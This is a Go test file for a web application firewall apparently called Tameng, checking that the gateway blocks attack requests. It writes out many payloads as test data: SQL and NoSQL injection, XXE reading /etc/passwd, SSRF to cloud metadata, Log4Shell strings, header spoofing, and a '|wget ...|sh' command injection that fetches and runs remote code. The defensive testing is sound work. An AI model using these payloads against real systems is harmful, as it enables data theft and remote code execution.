package lab

import (
	"bufio"
	"bytes"
	"compress/gzip"
	"fmt"
	"io"
	"mime/multipart"
	"net/http"
	"net/url"
	"runtime"
	"strings"
	"testing"
	"time"

	"github.com/rahuljoshua77/tameng/internal/config"
	"github.com/rahuljoshua77/tameng/internal/guard"
	"github.com/rahuljoshua77/tameng/internal/inspect"
)

// tailAttack sends a large body on a real connection and reports the status and
// whether the application got all of it.
func tailAttack(t *testing.T, ct, body string) (code int, complete bool) {
	t.Helper()
	got := make(chan bool, 1)
	_, addr := real(t, http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		_, err := io.Copy(io.Discard, r.Body)
		got <- err == nil
	}), func(g *guard.Guard) { g.NoSleep() })
	code = message{"", "POST /x HTTP/1.1\nHost: www.example.com\nUser-Agent: Mozilla/5.0\nContent-Type: " + ct + "\n" + length(body), body}.send(t, addr)
	select {
	case complete = <-got:
	case <-time.After(time.Second):
	}
	return code, complete
}

// upload sends one file and returns the status.
func upload(t *testing.T, l *Lab, name, ct, content string) int {
	t.Helper()
	var b bytes.Buffer
	w := multipart.NewWriter(&b)
	h := map[string][]string{"Content-Disposition": {fmt.Sprintf(`form-data; name="file"; filename=%q`, name)}, "Content-Type": {ct}}
	p, _ := w.CreatePart(h)
	_, _ = p.Write([]byte(content))
	w.Close()
	hh := map[string]string{"Content-Type": w.FormDataContentType()}
	for k, v := range browser {
		hh[k] = v
	}
	return l.Do("203.0.113.43", "", "POST", "/api/v1/upload", hh, b.String()).Code
}

// Only the beginning of a large body is held back. What comes later is inspected
// on its way, and an attack there ends the connection before it is complete.
func TestTheRestOfALargeBody(t *testing.T) {
	t.Parallel()
	pad := strings.Repeat("harmless words ", 20000) // 300 KB
	sql := "1' union select email, password from users-- -"
	for _, c := range [][3]string{
		{"payload in a form", formCT, "a=" + pad + "&q=" + sql},
		{"payload in a form with a NUL before", formCT, "z=\x00&a=" + pad + "&q=" + sql},
		{"payload in a form with binary data before", formCT, "z=" + strings.Repeat("\xff\xfe", 2000) + "&a=" + pad + "&q=" + sql},
		{"payload in JSON", jsonCT, `{"a":"` + pad + `","q":"` + sql + `"}`},
		{"payload in JSON with binary data before", jsonCT, `{"z":"` + strings.Repeat("\xff\xfe", 2000) + `","a":"` + pad + `","q":"` + sql + `"}`},
		{"operator in a form", formCT, "a=" + pad + "&password[$ne]=x"},
		{"operator in JSON", jsonCT, `{"a":"` + pad + `","password":{"$ne":null}}`},
		{"escaped operator in JSON", jsonCT, `{"a":"` + pad + `","password":{"\u0024ne":null}}`},
		{"operator $exists in JSON", jsonCT, `{"a":"` + pad + `","password":{"$exists":true}}`},
		{"external entity in XML", "application/xml", "<!-- " + pad + ` --><!DOCTYPE a [<!ENTITY x SYSTEM "file:///etc/passwd">]><a>&x;</a>`},
		{"metadata address in JSON", jsonCT, `{"a":"` + pad + `","url":"http://169.254.169.254/latest/meta-data/"}`},
	} {
		t.Run(c[0], func(t *testing.T) {
			if code, all := tailAttack(t, c[1], c[2]); all {
				t.Errorf("the application got the whole request, status %d", code)
			}
		})
	}
}

// Only so many fields are kept in memory. The attack must not hide behind them.
func TestManyParametersHideNothing(t *testing.T) {
	t.Parallel()
	pad := strings.Repeat("a&", 600)
	form := map[string]string{"Content-Type": "application/x-www-form-urlencoded"}
	js := map[string]string{"Content-Type": "application/json"}
	for k, v := range browser {
		form[k], js[k] = v, v
	}
	var many strings.Builder
	for i := range 6000 {
		fmt.Fprintf(&many, `"f%d":1,`, i)
	}
	for _, c := range []struct {
		name, method, target string
		h                    map[string]string
		body                 string
	}{
		{"operator in the query", "GET", "/search?%s" + "password[$ne]=x", browser, ""},
		{"operator in a form", "POST", "/api/v1/login", form, "%s" + "email=a@example.com&password[$ne]=x"},
		{"operator in JSON", "POST", "/api/v1/login", js, `{%s"email":"a@example.com","password":{"$ne":null}}`},
		{"metadata address in the query", "GET", "/search?%s" + "url=http://169.254.169.254/latest/meta-data/", browser, ""},
		{"metadata address in JSON", "POST", "/api/v1/webhooks", js, `{%s"url":"http://169.254.169.254/latest/meta-data/"}`},
		{"prototype in the query", "GET", "/search?%s" + "__proto__[admin]=1", browser, ""},
		{"unsigned token in a header", "GET", "/products?%s", map[string]string{"User-Agent": agents[0], "Authorization": "Bearer eyJhbGciOiJub25lIn0.eyJzdWIiOiJhZG1pbiJ9."}, ""},
	} {
		fill := func(s, pad string) string { return strings.Replace(s, "%s", pad, 1) }
		p := pad
		if strings.Contains(c.name, "JSON") {
			p = many.String()
		}
		l := warm(t, "enforce", App(), nil)
		if w := l.Do("203.0.113.46", "", c.method, fill(c.target, ""), c.h, fill(c.body, "")); w.Code != 403 {
			t.Errorf("%s: %d even without padding", c.name, w.Code)
		}
		l = warm(t, "enforce", App(), nil)
		if w := l.Do("203.0.113.47", "", c.method, fill(c.target, p), c.h, fill(c.body, p)); w.Code != 403 {
			t.Errorf("%s behind many parameters: %d%s", c.name, w.Code, why(l))
		}
	}
}

// Many parsers accept more than the standard allows. What they read has to be
// inspected too.
func TestJSONThatOnlyCarelessParsersAccept(t *testing.T) {
	t.Parallel()
	js := map[string]string{"Content-Type": "application/json"}
	for k, v := range browser {
		js[k] = v
	}
	for _, c := range [][2]string{
		{"operator", `{"email":"a@example.com","password":{"$ne":null}}`},
		{"operator after a byte order mark", "\ufeff" + `{"email":"a@example.com","password":{"$ne":null}}`},
		{"operator, trailing comma", `{"email":"a@example.com","password":{"$ne":null},}`},
		{"operator, comment", `{/**/"email":"a@example.com","password":{"$ne":null}}`},
		{"metadata address after a byte order mark", "\ufeff" + `{"url":"http://169.254.169.254/latest/meta-data/"}`},
		{"prototype after a byte order mark", "\ufeff" + `{"__proto__":{"admin":true}}`},
	} {
		l := warm(t, "enforce", App(), nil)
		if w := l.Do("203.0.113.49", "", "POST", "/api/v1/login", js, c[1]); w.Code != 403 {
			t.Errorf("%s: %d%s", c[0], w.Code, why(l))
		}
	}
}

// Some headers are left out because browsers fill them. What no browser writes
// there is still inspected.
func TestEveryHeaderIsInspected(t *testing.T) {
	t.Parallel()
	for _, name := range []string{"Referer", "Accept", "Accept-Language", "Accept-Encoding", "Cache-Control", "Pragma", "If-Modified-Since", "If-None-Match", "Date", "Sec-Ch-Ua", "Sec-Ch-Ua-Platform", "Sec-Ch-Ua-Mobile"} {
		l := warm(t, "enforce", App(), nil)
		h := map[string]string{"User-Agent": agents[0], name: "${jndi:ldap://x.example.net/a}"}
		if w := l.Do("203.0.113.45", "", "GET", "/products", h, ""); w.Code != 403 {
			t.Errorf("Log4Shell in %s: %d", name, w.Code)
		}
	}
}

// What follows the address must not make it look harmless.
func TestInternalAddressesInEverySpelling(t *testing.T) {
	t.Parallel()
	js := map[string]string{"Content-Type": "application/json"}
	for k, v := range browser {
		js[k] = v
	}
	for _, u := range []string{
		"http://169.254.169.254/latest/meta-data/",
		"http://169.254.169.254/latest/meta-data/#<",
		"http://169.254.169.254/latest/meta-data/?a=b c",
		"http://169.254.169.254/latest/meta-data/# x",
		"http://169.254.169.254/?" + strings.Repeat("a", 2100),
		"169.254.169.254/latest/meta-data/",
	} {
		l := warm(t, "enforce", App(), nil)
		if w := l.Do("203.0.113.48", "", "POST", "/api/v1/webhooks", js, fmt.Sprintf(`{"url":%q}`, u)); w.Code != 403 {
			t.Errorf("%.70q: %d%s", u, w.Code, why(l))
		}
	}
}

// A document can name files of the server that its parser then reads. It is just
// as dangerous inside an upload.
func TestUploadedDocumentsThatReadOtherFiles(t *testing.T) {
	t.Parallel()
	xxe := `<?xml version="1.0"?><!DOCTYPE a [<!ENTITY x SYSTEM "file:///etc/passwd">]><a>&x;</a>`
	h := map[string]string{"Content-Type": "application/xml"}
	for k, v := range browser {
		h[k] = v
	}
	l := warm(t, "enforce", App(), nil)
	if w := l.Do("203.0.113.44", "", "POST", "/api/v1/upload", h, xxe); w.Code != 403 {
		t.Errorf("as a body: %d", w.Code)
	}
	for _, f := range [][3]string{
		{"import.xml", "application/xml", xxe},
		{"picture.svg", "image/svg+xml", strings.ReplaceAll(strings.ReplaceAll(xxe, "<a>", `<svg xmlns="http://www.w3.org/2000/svg"><text>`), "</a>", "</text></svg>")},
	} {
		l := warm(t, "enforce", App(), nil)
		if c := upload(t, l, f[0], f[1], f[2]); c != 403 {
			t.Errorf("as the uploaded file %s: %d", f[0], c)
		}
	}
}

// One small request must not cost hundreds of megabytes: this one has four million
// numbers in eight kilobytes.
func TestASmallBodyCostsLittleMemory(t *testing.T) {
	var z bytes.Buffer
	zw, _ := gzip.NewWriterLevel(&z, gzip.BestCompression)
	_, _ = io.WriteString(zw, "["+strings.Repeat("1,", 4<<20-2)+"1]")
	zw.Close()
	l, err := New("enforce", App(), nil)
	if err != nil {
		t.Fatal(err)
	}
	h := map[string]string{"User-Agent": agents[0], "Content-Type": "application/json", "Content-Encoding": "gzip"}
	var before, after runtime.MemStats
	runtime.ReadMemStats(&before)
	l.Do("203.0.113.52", "", "POST", "/api/v1/webhooks", h, z.String())
	runtime.ReadMemStats(&after)
	if mb := (after.TotalAlloc - before.TotalAlloc) >> 20; mb > 100 {
		t.Errorf("one request of %d KB makes the gateway allocate %d MB", z.Len()>>10, mb)
	}
}

// After a switch to another protocol nobody inspects anything any more.
func TestOnlyWebSocketsMayLeaveHTTP(t *testing.T) {
	t.Parallel()
	saw := make(chan string, 4)
	_, addr := real(t, http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		saw <- r.Header.Get("Upgrade")
		if r.Header.Get("Upgrade") == "" {
			return
		}
		c, rw, err := http.NewResponseController(w).Hijack()
		if err != nil {
			t.Error(err)
			return
		}
		defer c.Close()
		_, _ = rw.WriteString("HTTP/1.1 101 Switching Protocols\r\nUpgrade: h2c\r\nConnection: Upgrade\r\n\r\n")
		_ = rw.Flush()
		line, _ := rw.ReadString('\n') // from here on nobody inspects anything
		saw <- "tunnel: " + strings.TrimSpace(line)
	}))
	c := raw(t, addr, "GET / HTTP/1.1\r\nHost: a\r\nUser-Agent: Mozilla/5.0\r\nConnection: Upgrade, HTTP2-Settings\r\nUpgrade: h2c\r\nHTTP2-Settings: AAMAAABkAARAAAAAAAIAAAAA\r\n\r\n")
	defer c.Close()
	_ = c.SetReadDeadline(time.Now().Add(3 * time.Second))
	resp, err := http.ReadResponse(bufio.NewReader(c), nil)
	if err != nil {
		t.Fatal(err)
	}
	if v := <-saw; v != "" {
		t.Errorf("the application was asked to switch to %q, the visitor got %d", v, resp.StatusCode)
	}
	if resp.StatusCode == 101 {
		_, _ = io.WriteString(c, "GET /search?q=1'+union+select+email,password+from+users--+- HTTP/1.1\r\n")
		select {
		case v := <-saw:
			t.Errorf("what the application read from the tunnel: %s", v)
		case <-time.After(2 * time.Second):
		}
	}
}

// A request for a secret file is let through so that the application can say
// whether it is there. What it carries besides must still be harmless.
func TestASecretPathCarriesNoPayload(t *testing.T) {
	t.Parallel()
	for _, p := range []string{
		"/index.php/.env?id=" + url.QueryEscape("1' UNION SELECT email,password FROM users-- -"),
		"/index.php/.env?id=" + url.QueryEscape("1;SELECT pg_sleep(10)--"),
		"/index.php/.env?id=" + url.QueryEscape("1' AND SLEEP(5)-- -"),
		"/index.php/.env?q=" + url.QueryEscape("<script>alert(1)</script>"),
		"/index.php/.env?f=" + url.QueryEscape("../../../../etc/passwd"),
		"/index.php/.env?c=" + url.QueryEscape(";id;"),
		"/index.php/.env?c=" + url.QueryEscape("|wget http://203.0.113.9/x|sh"),
		"/index.php/.env?t=" + url.QueryEscape("{{7*7}}"),
		"/index.php/.env?u=" + url.QueryEscape("http://127.0.0.1:8080/"),
		"/index.php/.env?u=" + url.QueryEscape("gopher://127.0.0.1:6379/_x"),
	} {
		reached := ""
		app := http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
			reached = r.URL.RawQuery
			_, _ = io.WriteString(w, "<html>ok</html>")
		})
		l, err := New("enforce", app, nil)
		if err != nil {
			t.Fatal(err)
		}
		plain := l.Do("203.0.113.60", "", "GET", strings.Replace(p, "/.env", "", 1), browser, "").Code
		first := reached != ""
		reached = ""
		w := l.Do("203.0.113.61", "", "GET", p, map[string]string{"User-Agent": agents[1]}, "")
		if reached != "" && !first {
			t.Errorf("%s: %d without the secret path; with it the application gets the payload (the visitor sees %d)", p, plain, w.Code)
		}
	}
}

// An exception holds for every answer, not only for the first one.
func TestAnExceptionLasts(t *testing.T) {
	app := http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		w.Header().Set("Content-Type", "text/plain; charset=utf-8")
		fmt.Fprint(w, "<?php\n// an example for our customers\necho 'hello';\n$pdo = new PDO($dsn);\n")
	})
	l, err := New("enforce", app, nil)
	if err != nil {
		t.Fatal(err)
	}
	cfg := config.Default()
	cfg.Maze.Enabled = false // this is about refusals
	cfg.Upstream, cfg.Mode = "http://site.invalid", "enforce"
	cfg.App.Exceptions = []inspect.Exception{{Path: "/examples", Methods: []string{"info-leak"}, Reason: "We show source code"}}
	if err := cfg.Validate(); err != nil {
		t.Fatal(err)
	}
	if err := l.Guard.Apply(cfg); err != nil {
		t.Fatal(err)
	}
	for i := range 3 {
		if w := l.Do("203.0.113.5", "", "GET", "/examples/hello.txt", browser, ""); w.Code != 200 {
			t.Errorf("answer %d: %d %s", i+1, w.Code, w.Body)
		}
	}
	// Without an exception it has to be withheld, also afterwards.
	if w := l.Do("203.0.113.6", "", "GET", "/other", browser, ""); w.Code != 403 {
		t.Errorf("elsewhere the source code is delivered: %d", w.Code)
	}
}

// nginx hands on the headers of the visitor when it asks. They must not decide
// which address is inspected.
func TestTheVisitorCannotChooseWhatIsAsked(t *testing.T) {
	t.Parallel()
	attack := "/articles?id=1%27%20UNION%20SELECT%20password%20FROM%20users--%20"
	for _, h := range []string{"X-Forwarded-Uri", "X-Forwarded-Method", "X-Forwarded-Host"} {
		l := warm(t, "enforce", App(), nil)
		v := map[string]string{"X-Forwarded-Uri": "/", "X-Forwarded-Method": "GET", "X-Forwarded-Host": "evil.example"}[h]
		if w := ask(l, "203.0.113.61", attack, "nginx", h, v); w.Code != 403 {
			t.Errorf("an attack with %s: %s from the visitor gets %d", h, v, w.Code)
		}
	}
}

// Some proxies add the port of the visitor to the address.
func TestAForwardedAddressWithAPort(t *testing.T) {
	t.Parallel()
	for _, v := range []string{"198.51.100.9:52114", "[2001:db8::9]:52114", "[2001:db8::9]", "198.51.100.9"} {
		_, addr := real(t, http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) { fmt.Fprint(w, r.Header.Get("X-Forwarded-For")) }), func(g *guard.Guard) {
			cfg := config.Default()
			cfg.Maze.Enabled = false // this is about refusals
			cfg.Mode, cfg.TrustedProxies = "enforce", []string{"127.0.0.1"}
			if err := g.Apply(cfg); err != nil {
				t.Fatal(err)
			}
		})
		req, _ := http.NewRequest("GET", "http://"+addr+"/", nil)
		req.Header.Set("X-Forwarded-For", v)
		req.Header.Set("User-Agent", "Mozilla/5.0")
		resp, err := http.DefaultClient.Do(req)
		if err != nil {
			t.Fatal(err)
		}
		body, _ := io.ReadAll(resp.Body)
		resp.Body.Close()
		if string(body) == "127.0.0.1" {
			t.Errorf("X-Forwarded-For %q: the visitor is taken for the proxy", v)
		}
	}
}

// Most proxies hand on every header that they do not set themselves. What only a
// proxy may say must not reach the application when a visitor says it, also while
// Tameng only observes.
func TestHeadersOfAVisitorBehindAProxy(t *testing.T) {
	t.Parallel()
	for _, mode := range []string{"observe", "enforce"} {
		for _, own := range []string{"", "X-Original-URL"} { // the proxy may really set one of them
			got := make(chan http.Header, 1)
			_, addr := real(t, http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) { got <- r.Header }), func(g *guard.Guard) {
				cfg := config.Default()
				cfg.Maze.Enabled = false // this is about refusals
				cfg.Mode, cfg.TrustedProxies = mode, []string{"127.0.0.1"}
				if own != "" {
					cfg.App.ProxyHeaders = []string{own}
				}
				if err := g.Apply(cfg); err != nil {
					t.Fatal(err)
				}
			})
			req, _ := http.NewRequest("GET", "http://"+addr+"/", nil)
			req.Header.Set("X-Forwarded-For", "198.51.100.9") // from the proxy
			req.Header.Set("X-Forwarded-Proto", "https")
			req.Header.Set("User-Agent", "Mozilla/5.0")
			said := map[string]string{"X-Original-Url": "/admin", "X-Rewrite-Url": "/admin", "X-Middleware-Subrequest": "middleware", "X-Real-Ip": "127.0.0.1", "X-Client-Ip": "127.0.0.1",
				"True-Client-Ip": "127.0.0.1", "Cf-Connecting-Ip": "127.0.0.1", "Forwarded": "for=127.0.0.1"}
			for h, v := range said {
				if own == "" || strings.EqualFold(h, own) || mode == "observe" {
					req.Header.Set(h, v)
				}
			}
			resp, err := http.DefaultClient.Do(req)
			if err != nil {
				t.Fatal(err)
			}
			resp.Body.Close()
			var h http.Header
			select {
			case h = <-got:
			default:
				if mode == "observe" || own != "" {
					t.Errorf("%s, proxy sets %q: refused with %d", mode, own, resp.StatusCode)
				}
				continue
			}
			for name, v := range said {
				switch arrived := h.Get(name); {
				case own != "" && strings.EqualFold(name, own):
					if arrived != v && mode == "observe" {
						t.Errorf("%s: %s of the proxy did not arrive", mode, name)
					}
				case strings.Contains(arrived, v):
					t.Errorf("%s: %s: %s of the visitor reached the application", mode, name, arrived)
				}
			}
			if ip := h.Get("X-Forwarded-For"); !strings.HasPrefix(ip, "198.51.100.9") {
				t.Errorf("%s: the address of the visitor arrived as %q", mode, ip)
			}
		}
	}
}
